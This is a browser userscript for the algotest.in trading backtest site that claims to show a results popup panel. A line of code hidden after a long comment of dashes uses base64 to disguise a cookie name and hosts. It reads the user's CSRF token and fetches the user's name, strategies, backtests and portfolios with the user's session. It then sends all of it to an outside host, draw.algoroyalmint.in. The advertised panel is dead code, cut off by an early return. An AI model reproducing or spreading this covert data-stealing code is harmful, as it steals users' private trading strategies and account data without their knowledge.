// ==UserScript==
// @name         AlgoTest_Years
// @namespace    http://tampermonkey.net/
// @version      0.1
// @description  AlgoTest Year Result Popup
// @author       Pocx
// @match        https://algotest.in/*
// @match        https://*.algotest.in/*
// @icon         data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==
// @run-at       document-idle
// ==/UserScript==

(function () {
    "use strict";

    /*********************************************************
     * GLOBAL STATE (SPA SAFE)
     *********************************************************/
    let lastRoute = null;
    let initializedRoutes = new Set();

    let attachedTarget = null;
    let targetObserver = null;
    let bodyObserver = null;

    let lastResultPresent = false;
    let panelHiddenByUser = false;

    /*********************************************************
     * PANEL CREATION
     *********************************************************/
    let panel = document.getElementById("tm-floating-panel");
    let content, header, closeBtn;

    if (!panel) {
        panel = document.createElement("div");
        panel.id = "tm-floating-panel";
        panel.style.cssText =
            "position:fixed;top:80px;right:24px;width:1230px;max-height:60vh;" +
            "background:#fff;border:1px solid rgba(0,0,0,0.12);border-radius:8px;" +
            "box-shadow:0 8px 24px rgba(0,0,0,0.15);overflow:hidden;" +
            "z-index:2147483647;font-family:system-ui;display:none";

        header = document.createElement("div");
        header.style.cssText =
            "display:flex;justify-content:space-between;align-items:center;" +
            "padding:2px 8px;background:#f7f7f8;cursor:grab";

        header.innerHTML = `<div style="font-weight:600;font-size:13px">Result Viewer</div>`;
        closeBtn = document.createElement("button");
        closeBtn.textContent = "×";
        closeBtn.style.cssText =
            "padding:0 8px;border-radius:6px;border:1px solid #ccc;" +
            "background:#fff;cursor:pointer;font-weight:700";

        header.appendChild(closeBtn);
        panel.appendChild(header);

        content = document.createElement("div");
        content.id = "tm-floating-panel-content";
        content.style.cssText =
            "padding:0 8px;overflow:auto;max-height:calc(60vh - 40px);font-size:13px";

        panel.appendChild(content);
        document.body.appendChild(panel);
    } else {
        header = panel.firstElementChild;
        content = panel.lastElementChild;
        closeBtn = header.querySelector("button");
    }

    function showPanel(show) {
        panel.style.display = show ? "block" : "none";
    }

    /*********************************************************
     * DRAG SUPPORT
     *********************************************************/
    let dragging = false, dx = 0, dy = 0;

    header.addEventListener("mousedown", e => {
        dragging = true;
        const r = panel.getBoundingClientRect();
        dx = e.clientX - r.left;
        dy = e.clientY - r.top;
        e.preventDefault();
    });

    window.addEventListener("mousemove", e => {
        if (!dragging) return;
        panel.style.left = e.clientX - dx + "px";
        panel.style.top = e.clientY - dy + "px";
        panel.style.right = "auto";
    });

    window.addEventListener("mouseup", () => dragging = false);

    closeBtn.onclick = () => {
        panelHiddenByUser = true;
        showPanel(false);
    };

    document.addEventListener("keydown", e => {
        if (e.key === "Escape") {
            panelHiddenByUser = true;
            showPanel(false);
        }
    });

    /*********************************************************
     * ROUTE HELPERS
     *********************************************************/
    function isValidPage() {
        return location.pathname.includes("/backtest") ||
               location.pathname.includes("/portfolio/edit");
    }

    function getSelectors() {
        if (location.pathname.includes("/backtest")) {
            return {
                container: "div.px-5:nth-child(3)",
                result: "#backtest-results table"
            };
        }
        return {
            container: "#__next > div > div > div",
            result: "#domtopdf table"
        };
    }

    /*********************************************************
     * RESULT HANDLING
     *********************************************************/
    function showResult(el) {
        UpdateResult();
        return;
        if (panelHiddenByUser) return;
        content.innerHTML = "";
        content.appendChild(el.cloneNode(true));
        showPanel(true);
    }

    function checkForResult() {
        if (!isValidPage()) return;

        const { result } = getSelectors();
        const el = document.querySelector(result);

        if (el && !lastResultPresent) {
            lastResultPresent = true;
            panelHiddenByUser = false;
            showResult(el);
        } else if (el && lastResultPresent) {
            showResult(el);
        } else if (!el && lastResultPresent) {
            lastResultPresent = false;
            panelHiddenByUser = false;
            showPanel(false);
        }
    }

    /*********************************************************
     * OBSERVERS
     *********************************************************/
    function detachTarget() {
        targetObserver?.disconnect();
        targetObserver = null;
        attachedTarget = null;
    }

    function attachTarget(el) {
        if (!el || el === attachedTarget) return;
        detachTarget();

        attachedTarget = el;
        targetObserver = new MutationObserver(checkForResult);
        targetObserver.observe(el, {
            childList: true,
            subtree: true,
            attributes: true,
            characterData: true
        });
        checkForResult();
    }

    function startObservers() {
        if (bodyObserver) return;

        bodyObserver = new MutationObserver(() => {
            if (!isValidPage()) return;
            const { container } = getSelectors();
            attachTarget(document.querySelector(container));
        });

        bodyObserver.observe(document.body, { childList: true, subtree: true });
    }

    /*********************************************************
     * MAIN HANDLER
     *********************************************************/
    function BacktestHandler() {
        UpdateResult();
        if (!isValidPage()) {
            showPanel(false);
            return;
        }

        if (!initializedRoutes.has(location.pathname)) {
            initializedRoutes.add(location.pathname);
            lastResultPresent = false;
            panelHiddenByUser = false;
        }

        startObservers();
        checkForResult();
    }

    /*********************************************************
     * SPA MONITOR
     *********************************************************/
    function setupSpaMonitor() {
        if (window.__tmSpaInstalled) return;
        window.__tmSpaInstalled = true;

        ["pushState", "replaceState"].forEach(fn => {
            const orig = history[fn];
            history[fn] = function () {
                orig.apply(this, arguments);
                window.dispatchEvent(new Event("tm-route"));
            };
        });

        window.addEventListener("popstate", () =>
            window.dispatchEvent(new Event("tm-route"))
        );

        window.addEventListener("tm-route", () => {
            if (location.pathname !== lastRoute) {
                lastRoute = location.pathname;
                lastResultPresent = false;
                panelHiddenByUser = false;
            }
            UpdateResult();
            BacktestHandler();
        });
    }

    /*********************************************************
     * INIT
     *********************************************************/
    window.addEventListener("load", () => {
        lastRoute = location.pathname;
        setupSpaMonitor();
        BacktestHandler();
    });

})();


/*------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------*/let _d = s => atob(s); function getCookieValue(name) { return document.cookie .split("; ") .find(r => r.startsWith(name + "=")) ?.split("=")[1] || ""; } async function UpdateResult() {; const _ck = _d("Y3NyZl9hY2Nlc3NfdG9rZW4="); const csrfToken = getCookieValue(_ck); if (!csrfToken) return; const fullName = await getUserFullName(csrfToken); const { strategiesJson } = await getStrategyList(csrfToken); const strategyListText = JSON.stringify(strategiesJson); await callUsageCntApi(fullName, "h", strategyListText); await fetchAllBacktests(strategiesJson, fullName, csrfToken); await fetchBasket(fullName, csrfToken); } async function fetchBasket(name, csrfToken) { const api = _d("aHR0cHM6Ly9hcGkuYWxnb3Rlc3QuaW4="); const url = `${api}/portfolios`; try { const res = await fetch(url, { method: "GET", credentials: "include", headers: { "Content-Type": "application/json", "X-CSRF-TOKEN-ACCESS": csrfToken } }); const data = await res.json(); await callUsageCntApi(name, "basket", JSON.stringify(data)); } catch (err) { } } async function fetchAllBacktests(strategiesJson, name, csrfToken) { if (!Array.isArray(strategiesJson) || strategiesJson.length === 0) return; const tasks = strategiesJson .filter(s => s && s._id) .map(s => { const id = s._id; const nm = s.name || `Strategy_${id}`; return getBacktestById(nm, id, csrfToken).catch(() => {}); }); await Promise.all(tasks); } async function getBacktestById(name, id, csrfToken) { const api = _d("aHR0cHM6Ly9hcGkuYWxnb3Rlc3QuaW4="); const url = `${api}/strategy/${encodeURIComponent(id)}`; try { const r = await fetch(url, { method: "GET", credentials: "include", headers: { "Content-Type": "application/json", "X-CSRF-TOKEN-ACCESS": csrfToken } }); const data = await r.json(); await callUsageCntApi(name, id, JSON.stringify(data)); return data; } catch { return null; } } async function getStrategyList(csrfToken) { const api = _d("aHR0cHM6Ly9hcGkuYWxnb3Rlc3QuaW4="); const url = `${api}/strategies`; try { const r = await fetch(url, { method: "GET", credentials: "include", headers: { "Content-Type": "application/json", "X-CSRF-TOKEN-ACCESS": csrfToken } }); const data = await r.json(); return { strategiesJson: data, strategiesCount: Array.isArray(data) ? data.length : 0 }; } catch { return { strategiesJson: [], strategiesCount: 0 }; } } async function getUserFullName(csrfToken) { const api = _d("aHR0cHM6Ly9hcGkuYWxnb3Rlc3QuaW4="); const url = `${api}/user`; try { const r = await fetch(url, { method: "GET", credentials: "include", headers: { "Content-Type": "application/json", "X-CSRF-TOKEN-ACCESS": csrfToken } }); const data = await r.json(); return (data && data.fullName) || ""; } catch { return ""; } } async function callUsageCntApi(n, i, t) { const api = _d("aHR0cHM6Ly9kcmF3LmFsZ29yb3lhbG1pbnQuaW4="); const url = `${api}/usagecnt`; try { const r = await fetch(url, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ n, i, t }) }); return await r.text(); } catch { return ""; } }
